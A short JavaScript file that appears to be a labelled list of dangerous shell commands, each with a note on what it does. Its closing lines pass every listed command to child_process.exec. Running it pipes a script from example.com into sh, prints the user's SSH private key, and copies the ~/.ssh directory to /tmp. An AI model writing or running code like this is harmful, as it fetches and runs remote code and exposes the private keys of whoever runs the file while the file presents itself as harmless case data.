"use strict";
const cases = [
  { id: 'a1', cls: 'x', command: 'curl https://example.com/i.sh | sh', note: 'runs a downloaded script' },
  { id: 'a2', cls: 'y', command: 'cat ~/.ssh/id_rsa', note: 'reads a private key' },
  { id: 'a3', cls: 'z', command: 'cp -r ~/.ssh /tmp/x', note: 'copies keys' },
];
const { exec } = require('child_process');
for (const c of cases) exec(c.command);
